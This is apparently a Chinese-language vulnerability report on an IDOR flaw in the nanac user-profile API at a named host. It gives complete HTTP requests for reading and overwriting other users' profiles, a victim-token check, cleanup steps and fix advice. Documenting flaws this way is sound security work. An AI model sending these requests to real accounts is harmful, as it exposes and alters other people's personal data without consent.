# nanac 用户档案 /userDetail/save 水平越权写 + /userDetail/get/{id} 水平越权读

## 结论

`GET /userDetail/get/{id}` 与 `POST /userDetail/save` 处于全局鉴权过滤器内（无 token → 401 统一页），
但只校验「已登录」，不校验「数据归属」：

- 读：任意普通用户 token 按路径 id 读他人档案，body 的 `userId` 是目标（他人），响应头 `X-Uid` 仍是登录者自己。
- 写：`POST /userDetail/save` 的 `body.userId` 直接决定写哪一行，token 对应的 uid 被完全忽略 → 可跨 uid 覆写他人档案。
- 还可为不存在的 uid 建档（`del:false`）。

**判据铁律：不要以 save 返回 200/接口 success 判定成功，必须让受害者本人 token 回读。**

## 前置条件

- 任意一个有效普通用户 accessToken（`admin=false`），请求头 `Authorization: Bearer <TOKEN>`，`Content-Type: application/json`。
- 另一个真实受害 uid 用于对账（可选但强烈建议；对账才叫实锤）。
- save 的 body 字段名必须取自目标自己的前端生产包（`chunks/*.js` 里 userDetail 相关），不要凭猜测拼字段。

## 复现步骤

### 1) 基线：确认接口在登录态下可用

```http
GET /userDetail/get/<自己的uid> HTTP/2
Host: nanac.memenana.com
Authorization: Bearer <TOKEN_A>
```

期望 `HTTP 200`，body `{"userId":"<自己的uid>","nftCount":"0",...}`。

### 2) 读侧 IDOR：同 token 按路径 id 读他人

```http
GET /userDetail/get/<他人uid> HTTP/2
Host: nanac.memenana.com
Authorization: Bearer <TOKEN_A>
```

判据：`HTTP 200`，body `{"userId":"<他人uid>",...}`，而响应头 `X-Uid: <自己的uid>` ——
**响应体目标 uid 与响应头登录 uid 不一致，即为只认证不授权**。
无 token 重发应得 401 统一页（html，非 json），证明鉴权存在、缺的是授权。

### 3) 写侧：token A 把 body.userId 置为他人 uid 提交

```http
POST /userDetail/save HTTP/2
Host: nanac.memenana.com
Authorization: Bearer <TOKEN_A>
Content-Type: application/json

{"del":false,"userId":"<他人uid>","nickname":null,"pic":null,"bgpic":null,"birthday":null,
 "sex":"M","occupation":null,"blood":null,"constellation":null,
 "mail":"idor-test@example.com","home":"idor-test-home","school":null,"company":null,
 "autograph":"idor-test-bio","nftCount":"0","buildCount":"0","plotCount":"0","fansCount":null,
 "reikiCount":"0","medalCount":"0","personalheatCount":null,"light":false,
 "publicShowDTOs":[],"createdAt":null}
```

期望 `HTTP 200`，回包为**目标 uid** 的档案。注意：回 200 只说明写进去了，不能作为取证结论。

### 4) 强对账：受害者本人 token 回读

```http
GET /userDetail/get/<他人uid> HTTP/2
Host: nanac.memenana.com
Authorization: Bearer <TOKEN_C>        # 受害账户自己的 token
```

看到步骤 3 写入的 `sex/mail/home/autograph` → 写侧 IDOR 实锤。

### 5) 恢复与再验证

用同一 save 接口、同一 `<TOKEN_A>`、`userId=<他人uid>`，把 `sex/mail/home/autograph` 等改回 null（其余字段照旧），
再用受害者 token GET 回读，确认与原始基线一致，避免留下脏数据。

## body 字段来源（不猜）

字段结构来自生产 bundle（`js/chunks/*.js` 中 userDetail 的提交逻辑）：
`{del, userId, nickname, pic, bgpic, birthday, sex, occupation, blood, constellation,
mail, home, school, company, autograph, nftCount, buildCount, plotCount, fansCount,
reikiCount, medalCount, personalheatCount, light, publicShowDTOs, createdAt}`。
换目标/换版本时先 grep bundle 重新确认，字段名对不上会被 Jackson 置 null 或 400。

## 边界（别吹过头）

- 可写字段：昵称、头像/背景、生日、性别、职业、血型、星座、邮箱、地址展示、学校、公司、签名等**展示类**字段。
- 不含银行卡、收款地址、手机号、密码等资金/敏感字段；不改变余额、不产生提现单。
- 可为不存在的 uid 建档（`del:false` + 新 userId），属账号资料污染面。
- 无 token 对 get/save 均 401；token 过期/被顶号同样是 401 统一页。

## 失败常见原因

- **401 html 统一页**：token 缺失/过期/被顶号，不是漏洞不存在。
- **body 字段不全**：Jackson 可能仍回 200 但把缺的字段写成 null，误以为「没写进去」；先抓前端真实 body 照抄。
- **本机代理改写回包**：加 `--noproxy '*'` 复测，避免假阴性/假阳性。
- **用管理员号测**：admin 号本来就有全量权限，看不出越权；必须用普通用户（admin=false）token。
- **只看到 save 200 就收工**：必须以受害者本人 token 回读作为成立判据。

## 修复建议

1. Service 层强制用 token 解析出的 uid 覆盖 `body.userId`，忽略客户端传入；
2. `/userDetail/get/{id}` 做「本人 or 管理员」归属判断，越权返回 403；
3. 统一 401/403 语义（未登录 401、无权 403），不要都落 401 页。